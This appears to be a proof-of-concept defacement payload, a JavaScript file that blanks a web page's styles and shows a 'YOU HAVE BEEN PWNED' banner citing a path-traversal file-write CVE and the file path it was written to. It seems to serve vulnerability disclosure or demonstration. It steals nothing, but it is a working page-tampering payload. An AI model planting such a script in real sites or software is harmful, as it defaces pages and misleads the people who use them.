document.documentElement.dataset.demoTampered = 'true'
document.documentElement.lang = 'en'
document.title = 'PWNED'
document.head.querySelectorAll('style, link[rel="stylesheet"]').forEach(element => element.remove())
document.body.style.cssText = 'font-family:monospace;background:#111;color:#f33;text-align:center;margin-top:180px'
document.body.innerHTML = `
  <h1 style="font-size:96px;margin:0">YOU HAVE BEEN PWNED</h1>
  <p style="font-size:28px;color:#eee">CVE-2025-59304 - arbitrary file write via path traversal</p>
  <p style="font-size:20px;color:#888">Written to: /app/pwnd.js (escaped /tmp via ../)</p>
`
